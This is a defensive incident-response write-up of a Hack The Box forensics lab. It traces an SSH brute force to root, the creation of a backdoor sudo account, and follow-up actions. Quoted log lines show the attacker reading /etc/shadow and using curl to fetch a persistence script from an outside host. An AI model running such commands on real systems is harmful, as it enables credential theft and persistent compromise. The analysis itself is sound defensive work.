# Brutus: SSH brute force leading to root compromise

| | |
|---|---|
| **Source** | [Hack The Box Sherlock](https://app.hackthebox.com/sherlocks/Brutus) (retired) |
| **Difficulty** | Very Easy |
| **Category** | Digital forensics and incident response (DFIR) |
| **Evidence** | `auth.log` (authentication log), `wtmp` (login session records) |
| **Tools** | Ubuntu on WSL, `less`, `grep`, the supplied `utmp.py` parser, MITRE ATT&CK |
| **Completed** | 2026-12-28 |

## Executive summary

On March 6, 2024, an attacker guessed the `root` password on a Linux server through an automated SSH brute force attack. They logged in about a minute later and, in a session lasting under five minutes, created a second administrator account so they could return. They then used that account to read the server's password hashes and request a script from a public Linux persistence toolkit.

**Severity: critical.** The attacker had full control of the server. The main recommendation is to disable SSH password logins, starting with `root`.

## Scenario

A Confluence server was attacked through its SSH service. The task was to use two Linux logs to establish how the attacker got in and what they did next.

## Timeline

All times are UTC on 2024-03-06.

| Time | Event | Evidence |
|---|---|---|
| 06:31:31 | Rapid failed logins from `65.2.161[.]68` | `auth.log` |
| 06:31:40 | Password accepted for `root` from the same IP | `auth.log` |
| 06:32:44 | Second `root` login, session 37 opened | `auth.log` |
| 06:32:45 | Interactive terminal `pts/1` opened | `wtmp` |
| 06:34:18 | Account `cyberjunkie` created | `auth.log` |
| 06:35:15 | `cyberjunkie` added to the `sudo` group | `auth.log` |
| 06:37:24 | Session 37 closed | `auth.log`, `wtmp` |
| 06:37:35 | Attacker logged in as `cyberjunkie` | `wtmp` |
| 06:37:57 | `/etc/shadow` read through `sudo` | `auth.log` |
| 06:39:38 | `curl` run through `sudo` to request `linper.sh` | `auth.log` |

## Findings

Log excerpts are shortened: the server's hostname is removed and URLs are defanged.

### 1. The attacker used automated password guessing

One IP address made many login attempts within the same second, using several simultaneous connections. That is too fast for a person mistyping a password. The volume also triggered the SSH server's connection limit.

```
Mar  6 06:31:31 sshd[2325]: Invalid user admin from 65.2.161.68 port 46380
Mar  6 06:31:31 sshd[620]: error: beginning MaxStartups throttling
Mar  6 06:31:31 sshd[2327]: Invalid user admin from 65.2.161.68 port 46392
```

### 2. The attack succeeded against `root`

Nine seconds later, the server accepted a password for `root` from the same IP. `root` has unrestricted control of a Linux system, so the attacker did not need to escalate privileges.

```
Mar  6 06:31:40 sshd[2411]: Accepted password for root from 65.2.161.68 port 34782 ssh2
```

### 3. The attacker returned for a hands-on session

A second `root` login followed about a minute later. `auth.log` recorded session 37 opening at 06:32:44, and `wtmp` recorded a terminal opening at 06:32:45. The two sources together separate the automated login from the interactive one. The terminal session lasted 4 minutes 39 seconds.

```
Mar  6 06:32:44 systemd-logind[411]: New session 37 of user root.
Mar  6 06:37:24 systemd-logind[411]: Removed session 37.
```

### 4. The attacker created a privileged backdoor account

The attacker created `cyberjunkie`, set a password, and added it to the `sudo` group, which allows commands to be run as `root`. The entry `from=/dev/pts/1` matches the attacker's terminal.

This is a local account: `useradd` created it on the server itself, and its group was added to `/etc/group`.

```
Mar  6 06:34:18 useradd[2592]: new user: name=cyberjunkie, UID=1002, GID=1002, home=/home/cyberjunkie, shell=/bin/bash, from=/dev/pts/1
Mar  6 06:35:15 usermod[2628]: add 'cyberjunkie' to group 'sudo'
```

### 5. The attacker accessed the server's password hashes

Eleven seconds after leaving the `root` session, the attacker logged in as `cyberjunkie`. They then used `sudo` to read `/etc/shadow`, which stores the password hashes for local accounts. Hashes can be cracked offline, so every local password should be treated as exposed.

```
Mar  6 06:37:57 sudo: cyberjunkie : TTY=pts/1 ; PWD=/home/cyberjunkie ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
```

### 6. The backdoor account was used to request a persistence script

Less than two minutes later, the attacker used `sudo` to request `linper.sh`, part of a public Linux persistence toolkit.

```
Mar  6 06:39:38 sudo: cyberjunkie : TTY=pts/1 ; PWD=/home/cyberjunkie ; USER=root ; COMMAND=/usr/bin/curl hxxps://raw[.]githubusercontent[.]com/montysecurity/linper/main/linper.sh
```

**Limitation:** this entry shows the script was requested. It does not show whether it was saved or run.

## Indicators of compromise

| Type | Value | Context |
|---|---|---|
| IP address | `65.2.161[.]68` | Source of the brute force and later logins |
| Account | `cyberjunkie` (UID 1002) | Backdoor account with `sudo` rights |
| URL | `hxxps://raw[.]githubusercontent[.]com/montysecurity/linper/main/linper.sh` | Script requested by the attacker |

## MITRE ATT&CK mapping

| Tactic | Technique | ID | Evidence |
|---|---|---|---|
| Credential Access | Brute Force: Password Guessing | T1110.001 | Rapid failed logins from one IP |
| Initial Access | Valid Accounts: Local Accounts | T1078.003 | Login with the guessed `root` password |
| Persistence | Create Account: Local Account | T1136.001 | `cyberjunkie` created |
| Persistence, Privilege Escalation | Account Manipulation: Additional Local or Domain Groups | T1098.007 | Account added to `sudo` |
| Credential Access | OS Credential Dumping: /etc/passwd and /etc/shadow | T1003.008 | `/etc/shadow` read with `sudo` |
| Command and Control | Ingress Tool Transfer | T1105 | `curl` request for `linper.sh` |

## Recommendations

**Contain and recover**

- Isolate the server and preserve its logs and disk.
- Block the source IP and disable `cyberjunkie`.
- Rebuild from a known-good image. With `root` compromised, the system can't be trusted.
- Reset every local account password, along with any reused elsewhere, and replace keys stored on the server.

**Prevent it**

- Require SSH keys: set `PasswordAuthentication no`, `KbdInteractiveAuthentication no` and `PermitRootLogin no`.
- Limit SSH access to a VPN or approved IP addresses.
- Block repeated failures with a tool such as `fail2ban`, and use strong, unique passwords.

**Detect it next time**

- Alert on many failed SSH logins from one IP, and raise the severity if a success follows.
- Alert on any direct `root` login over SSH.
- Alert on new accounts and additions to the `sudo` group.
- Alert when `sudo` is used to read `/etc/shadow` or download files.

## What I learned

- **Two logs answer different questions.** `auth.log` shows when a password was accepted, while `wtmp` shows when a terminal session began.
- **Tools change between systems.** `utmpdump` was not available on my Ubuntu version, so I used the supplied parser and set the time zone to UTC.
- **Evidence has limits.** A logged download command does not prove the script was run.
